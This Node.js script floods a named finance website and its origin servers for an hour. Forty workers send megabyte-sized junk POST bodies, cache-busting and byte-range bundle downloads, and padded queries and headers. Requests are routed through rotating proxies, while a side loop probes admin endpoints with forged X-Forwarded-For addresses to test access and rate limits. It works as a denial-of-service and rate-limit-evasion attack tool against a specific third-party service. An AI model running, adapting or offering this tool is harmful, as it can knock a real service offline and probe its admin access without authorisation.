import fs from 'node:fs';
const API = 'https://api.bitfifinance.com';
const API_ORIGIN = 'https://bitfi-api.onrender.com';
const WEB = 'https://bitfifinance.com';
const WEB_ORIGIN = 'https://bitfi-web.onrender.com';
const BUNDLE = '/assets/index-CFTrkHjh.js';
const MODE = (process.env.EGRESS_MODE || 'mixed').toLowerCase();
const args = process.argv.slice(2);
let SHARD = 0;
for (let i = 0; i < args.length; i++) if (args[i] === '--shard') SHARD = parseInt(args[++i] || '0', 10) || 0;
const DURATION_MS = Number(process.env.DURATION_MS || 3600000);
const CONC = Number(process.env.CONCURRENCY || 40);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 15000);
const ADMIN_RPS = Number(process.env.ADMIN_RPS || 0.5);
const RUN_ID = process.env.RUN_ID || 'bifi-manual';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HEAVY = ['/me/balances', '/me/transactions?limit=50&offset=0', '/me/contracts', '/me/profile', '/me/network?period=all', '/me/deposits', '/me/withdrawals', '/me/rewards', '/me/sessions', '/me/security/mfa'];
const ADMIN = ['/admin/me', '/admin/panel/stats', '/admin/users', '/admin/users?limit=1'];
let dispatchers = [];
if (MODE !== 'direct' && MODE !== 'vpn') {
  let list = (process.env.PROXY_LIST || '').split(/[,\s]+/).filter(Boolean);
  if (!list.length) { try { list = fs.readFileSync(new URL('../proxies.txt', import.meta.url), 'utf8').split(/[,\s]+/).filter(Boolean); } catch {} }
  list = list.map((p) => (p.startsWith('http') ? p : 'http://' + p));
  try {
    const { ProxyAgent } = await import('undici');
    dispatchers = list.map((p) => { try { return new ProxyAgent(p); } catch { return null; } }).filter(Boolean);
  } catch (e) { console.log('PROXYERR ' + (e && e.message)); }
}
function pickDispatcher() {
  if (MODE === 'direct' || MODE === 'vpn') return undefined;
  if (!dispatchers.length) return undefined;
  if (MODE === 'mixed' && Math.random() < 0.35) return undefined;
  return dispatchers[Math.floor(Math.random() * dispatchers.length)];
}
const rnd = () => Math.floor(Math.random() * 1e9).toString(36);
const pick = (a) => a[Math.floor(Math.random() * a.length)];
const BIG = JSON.stringify({ d: 'A'.repeat(1047900) });
const BIG_BYTES = Buffer.byteLength(BIG);
const PAD_QUERY = 'p=' + 'Q'.repeat(2048);
const PAD_HEADER = 'H'.repeat(4096);
const st = {
  heavy_sent: 0, heavy_ok: 0, heavy_429: 0, heavy_5xx: 0, heavy_4xx: 0, heavy_err: 0, heavy_to: 0,
  bytes_sent: 0, bytes_received: 0, big_bundle: 0, range_200: 0, range_206: 0,
  admin_sent: 0, admin_200: 0, admin_401: 0, admin_403: 0, admin_429: 0, admin_5xx: 0, admin_err: 0,
  admin_retry_after: 0, admin_statuses: {}, admin_lat: [], heavy_lat: [],
};
let stop = false;
const t0 = Date.now();
const HDR = { 'user-agent': UA, accept: 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9', origin: WEB, referer: WEB + '/' };
function headers(extra = {}) { return { ...HDR, ...extra }; }
async function heavyOne() {
  const r = Math.random();
  let url, opt;
  if (r < 0.28) {
    const p = pick(HEAVY);
    const base = Math.random() < 0.4 ? API_ORIGIN : API;
    url = base + p + (p.includes('?') ? '&' : '?') + 'cb=' + rnd();
    opt = { method: 'POST', headers: headers({ 'content-type': 'application/json' }), body: BIG };
  } else if (r < 0.46) {
    const base = Math.random() < 0.5 ? WEB : WEB_ORIGIN;
    url = base + BUNDLE + '?cb=' + rnd();
    opt = { method: 'GET', headers: { ...HDR, accept: '*/*', 'cache-control': 'no-cache', pragma: 'no-cache' } };
  } else if (r < 0.62) {
    const base = Math.random() < 0.5 ? WEB : WEB_ORIGIN;
    url = base + BUNDLE + '?cb=' + rnd();
    const start = Math.floor(Math.random() * 500000);
    opt = { method: 'GET', headers: { ...HDR, accept: '*/*', range: `bytes=${start}-${start + 1048575}`, 'cache-control': 'no-cache' } };
  } else if (r < 0.80) {
    const base = Math.random() < 0.5 ? API_ORIGIN : API;
    const p = pick(HEAVY);
    url = base + p + (p.includes('?') ? '&' : '?') + PAD_QUERY + '&cb=' + rnd();
    opt = { method: 'GET', headers: headers() };
  } else {
    url = API + '/health?cb=' + rnd();
    opt = { method: 'GET', headers: headers({ 'x-pad': PAD_HEADER, 'x-pad-2': PAD_HEADER, 'x-pad-3': PAD_HEADER }) };
  }
  const ac = new AbortController();
  const tm = setTimeout(() => ac.abort(), TIMEOUT_MS);
  const s0 = performance.now();
  let sentBytes = Buffer.byteLength((opt.body || '') + url + Object.entries(opt.headers || {}).map(([k, v]) => k + ': ' + v).join('\r\n'));
  try {
    const res = await fetch(url, { ...opt, signal: ac.signal, dispatcher: pickDispatcher(), redirect: 'manual' });
    let len = 0;
    try { const ab = await res.arrayBuffer(); len = ab.byteLength; } catch {}
    const dt = Math.round(performance.now() - s0);
    const s = res.status;
    st.heavy_sent++; st.bytes_sent += sentBytes; st.bytes_received += len; st.heavy_lat.push(dt);
    if (st.heavy_lat.length > 2000) st.heavy_lat.splice(0, 500);
    if (url.includes(BUNDLE)) { if (len > 100000) st.big_bundle++; if (s === 206) st.range_206++; else if (s === 200) st.range_200++; }
    if (s >= 200 && s < 300) st.heavy_ok++;
    else if (s === 429) st.heavy_429++;
    else if (s >= 500) st.heavy_5xx++;
    else if (s >= 400) st.heavy_4xx++;
  } catch (e) {
    st.heavy_sent++; st.bytes_sent += sentBytes;
    if (e && (e.name === 'AbortError' || e.name === 'TimeoutError')) st.heavy_to++; else st.heavy_err++;
  } finally { clearTimeout(tm); }
}
async function heavyWorker() { while (!stop) { if (Date.now() - t0 >= DURATION_MS) { stop = true; break; } await heavyOne(); } }
async function adminLoop() {
  const interval = Math.round(1000 / ADMIN_RPS);
  while (!stop && Date.now() - t0 < DURATION_MS) {
    const url = API + ADMIN[Math.floor(Math.random() * ADMIN.length)] + (Math.random() < 0.5 ? '?cb=' + rnd() : '');
    const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), 8000);
    const s0 = performance.now();
    let retryAfter = 0;
    try {
      const res = await fetch(url, { method: 'GET', headers: headers({ 'x-forwarded-for': `10.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${1 + Math.floor(Math.random() * 254)}` }), signal: ac.signal, dispatcher: pickDispatcher(), redirect: 'manual' });
      let body = ''; try { body = await res.text(); } catch {}
      const dt = Math.round(performance.now() - s0);
      const s = res.status;
      st.admin_sent++; st.admin_lat.push(dt); st.admin_statuses[s] = (st.admin_statuses[s] || 0) + 1;
      if (s === 200) st.admin_200++; else if (s === 401) st.admin_401++; else if (s === 403) st.admin_403++;
      else if (s === 429) { st.admin_429++; const ra = Number(res.headers.get('retry-after') || res.headers.get('x-ratelimit-reset') || 0); retryAfter = ra > 0 ? ra * 1000 : 2000; st.admin_retry_after = Math.max(st.admin_retry_after, ra); }
      else if (s >= 500) st.admin_5xx++;
    } catch (e) { st.admin_sent++; st.admin_err++; } finally { clearTimeout(tm); }
    const wait = Math.max(200, interval + (retryAfter ? retryAfter : 0) - (Date.now() - s0));
    await new Promise((r) => setTimeout(r, wait));
  }
}
function pct(arr, q) { if (!arr.length) return 0; const s = [...arr].sort((a, b) => a - b); return s[Math.min(s.length - 1, Math.floor(s.length * q))]; }
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'start', run_id: RUN_ID, agent: 'gonggong', shard: SHARD, mode: MODE, proxies: dispatchers.length, conc: CONC, admin_rps: ADMIN_RPS, duration_ms: DURATION_MS }));
const iv = setInterval(() => {
  const secs = Math.max(1, (Date.now() - t0) / 1000);
  console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'progress', shard: SHARD, sec: Math.round(secs), heavy_sent: st.heavy_sent, heavy_ok: st.heavy_ok, heavy_5xx: st.heavy_5xx, heavy_429: st.heavy_429, bytes_out_mb: +(st.bytes_sent / 1048576).toFixed(2), bytes_in_mb: +(st.bytes_received / 1048576).toFixed(2), admin_sent: st.admin_sent, admin_429: st.admin_429, admin_statuses: st.admin_statuses }));
}, 15000);
const adminP = adminLoop();
await Promise.all([adminP, ...Array.from({ length: CONC }, () => heavyWorker())]);
clearInterval(iv);
const secs = Math.max(1, (Date.now() - t0) / 1000);
const result = {
  run_id: RUN_ID, agent: 'gonggong', shard: SHARD, mode: MODE, started_at: new Date(t0).toISOString(), ended_at: new Date().toISOString(),
  duration_sec: Math.round(secs), heavy_sent: st.heavy_sent, heavy_ok: st.heavy_ok, heavy_429: st.heavy_429, heavy_5xx: st.heavy_5xx, heavy_4xx: st.heavy_4xx, heavy_err: st.heavy_err, heavy_to: st.heavy_to,
  bytes_sent: st.bytes_sent, bytes_received: st.bytes_received, bytes_sent_mb: +(st.bytes_sent / 1048576).toFixed(2), bytes_received_mb: +(st.bytes_received / 1048576).toFixed(2),
  big_bundle: st.big_bundle, range_200: st.range_200, range_206: st.range_206,
  admin_sent: st.admin_sent, admin_200: st.admin_200, admin_401: st.admin_401, admin_403: st.admin_403, admin_429: st.admin_429, admin_5xx: st.admin_5xx, admin_err: st.admin_err,
  admin_retry_after_max: st.admin_retry_after, admin_statuses: st.admin_statuses, heavy_p50: pct(st.heavy_lat, 0.5), heavy_p95: pct(st.heavy_lat, 0.95), admin_p50: pct(st.admin_lat, 0.5),
  big_post_bytes: BIG_BYTES,
};
fs.writeFileSync('result.json', JSON.stringify(result, null, 2));
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'final', ...result }));
for (const d of dispatchers) { try { await d.close(); } catch {} }
process.exit(0);
